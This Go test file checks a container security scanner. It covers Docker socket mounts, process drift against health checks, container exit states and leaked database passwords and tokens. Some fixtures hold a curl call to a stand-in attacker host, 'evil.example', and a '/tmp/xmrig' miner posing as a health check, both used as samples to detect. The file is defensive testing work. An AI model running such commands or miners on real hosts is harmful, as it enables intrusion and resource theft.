package scan

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/keelwatch/keelwatch/internal/docker"
	"github.com/keelwatch/keelwatch/internal/model"
)

func container(t *testing.T, js string) docker.ContainerJSON {
	t.Helper()
	var c docker.ContainerJSON
	if err := json.Unmarshal([]byte(js), &c); err != nil {
		t.Fatal(err)
	}
	return c
}

func TestSocketThroughAParentFolder(t *testing.T) {
	for src, want := range map[string]bool{"/var/run": true, "/run/": true, "/var/run/docker.sock": true, "/run/dbus": false, "/srv/run": false} {
		c := container(t, `{"Name":"/x","Mounts":[{"Type":"bind","Source":"`+src+`","Destination":"/host/run","RW":true}]}`)
		if f, ok := rulesOf(ContainerRules(c, nil))["docker-socket"]; ok != want || want && f.Severity != model.SevCritical {
			t.Errorf("%s: reported %v, want %v", src, ok, want)
		}
	}
}

func TestOwnHealthCheckIsNotDrift(t *testing.T) {
	for _, tc := range []struct {
		test, proc string
		drift      bool
	}{
		{`["CMD-SHELL","curl -f http://localhost/health || exit 1"]`, "/bin/sh -c curl -f http://localhost/health || exit 1", false},
		{`["CMD-SHELL","curl -f http://localhost/health || exit 1"]`, "curl -f http://localhost/health", false},
		{`["CMD-SHELL","curl -f http://localhost/health || exit 1"]`, "curl -f http://evil.example/x", true},
		{`["CMD","healthcheck.sh","--connect"]`, "/bin/bash /usr/local/bin/healthcheck.sh --connect", false},
		{`["CMD","healthcheck.sh","--connect"]`, "sh", true},
		{`["CMD-SHELL","sh -c 'pg_isready'"]`, "sh", true},
		{`["CMD-SHELL","pg_isready || exit 1"]`, "pg_isready", false},
	} {
		c := container(t, `{"Name":"/x","Config":{"Healthcheck":{"Test":`+tc.test+`}}}`)
		fs, seen := ProcessRules(c, []string{tc.proc}, map[string]bool{"app": true}, false)
		if _, got := rulesOf(fs)["proc-drift"]; got != tc.drift || (len(seen) > 0) != tc.drift {
			t.Errorf("%s with %q running: drift %v, learned %v, want %v", tc.test, tc.proc, got, seen, tc.drift)
		}
	}
	c := container(t, `{"Name":"/x","Config":{"Healthcheck":{"Test":["CMD","/tmp/xmrig"]}}}`)
	if fs, _ := ProcessRules(c, []string{"/tmp/xmrig"}, nil, true); len(fs) != 1 {
		t.Error("a miner used as health check was ignored")
	}
}

func TestStoppedAndRecoveredContainers(t *testing.T) {
	ago := func(d time.Duration) string { return time.Now().Add(-d).UTC().Format(time.RFC3339Nano) }
	for _, tc := range []struct {
		name, js, rule string
		want           model.Severity
	}{
		{"killed after docker stop", `{"State":{"Status":"exited","ExitCode":137},"HostConfig":{"RestartPolicy":{"Name":"unless-stopped"}}}`, "exited-error", model.SevInfo},
		{"out of memory", `{"State":{"Status":"exited","ExitCode":137,"OOMKilled":true}}`, "oom-killed", model.SevHigh},
		{"crashed", `{"State":{"Status":"exited","ExitCode":1},"HostConfig":{"RestartPolicy":{"Name":"unless-stopped"}}}`, "exited-error", model.SevMedium},
		{"recovered long ago", `{"RestartCount":9,"State":{"Status":"running","Running":true,"StartedAt":"` + ago(5*time.Hour) + `"}}`, "restart-loop", ""},
		{"restarted just now", `{"RestartCount":9,"State":{"Status":"running","Running":true,"StartedAt":"` + ago(time.Minute) + `"}}`, "restart-loop", model.SevHigh},
		{"restarting", `{"RestartCount":2,"State":{"Status":"restarting","Restarting":true,"StartedAt":"` + ago(5*time.Hour) + `"}}`, "restart-loop", model.SevHigh},
	} {
		if got := rulesOf(ContainerRules(container(t, tc.js), nil))[tc.rule].Severity; got != tc.want {
			t.Errorf("%s: %s is %q, want %q", tc.name, tc.rule, got, tc.want)
		}
	}
	ev := docker.Event{Type: "container", Action: "die"}
	ev.Actor.Attributes = map[string]string{"name": "x", "exitCode": "137"}
	if a := EventAlert(ev, nil); a != nil {
		t.Errorf("manual stop reported as %q", a.Title)
	}
}

func TestDatabaseURLWithVariable(t *testing.T) {
	for line, leak := range map[string]bool{
		"DATABASE_URL: postgres://app:${DB_PASSWORD}@db:5432/app":    false,
		"DATABASE_URL: postgres://app:$DB_PASSWORD@db/app":           false,
		"DATABASE_URL: postgres://app:${DB_PASSWORD:?set it}@db/app": false,
		"- redis://app:${P}@cache":                                   false,
		"DATABASE_URL: postgres://app:${DB_PASSWORD:-hunter22}@db/a": true,
		"DATABASE_URL: postgres://app:hunter22@db:5432/app":          true,
		"URLS: postgres://a:${P}@db,postgres://b:hunter22@db":        true,
	} {
		if got := len(scanText(line)) > 0; got != leak {
			t.Errorf("%s: reported %v, want %v", line, got, leak)
		}
	}
}

func TestComposeSecretKeepsItsIDWhenLinesMove(t *testing.T) {
	file := filepath.Join(t.TempDir(), "compose.yml")
	ids := func(content string) string {
		_ = os.WriteFile(file, []byte(content), 0o600)
		var out []string
		for _, f := range ComposeRules([]string{filepath.Dir(file)}) {
			out = append(out, f.ID)
		}
		return fmt.Sprint(out)
	}
	one := ids("API_TOKEN: abcdefgh12345678\n")
	if moved := ids("# note\n\nAPI_TOKEN: abcdefgh12345678\n"); moved != one {
		t.Error("moving the line changed the finding, so an accepted one comes back")
	}
	two := ids("API_TOKEN: another-secret-99\nAPI_TOKEN: abcdefgh12345678\n")
	if n := len(two); n < 2*len(one)-3 || two[len(two)-len(one)+1:] != one[1:] {
		t.Errorf("a new secret above took over the accepted ID: %s then %s", one, two)
	}
	if same := strings.Fields(ids("API_TOKEN: abcdefgh12345678\nAPI_TOKEN: abcdefgh12345678\n")); len(same) != 2 || strings.Trim(same[0], "[]") == strings.Trim(same[1], "[]") {
		t.Error("the same secret in two services must stay two findings")
	}
}

// Values in a running container are final: a $ there is part of the password.
func TestContainerPasswordsMayStartWithDollar(t *testing.T) {
	if hits := scanEnv([]string{"DATABASE_URL=postgres://app:$tr0ngPass1@db/app"}); len(hits) != 1 || !hits[0].Known {
		t.Errorf("not reported: %+v", hits)
	}
}
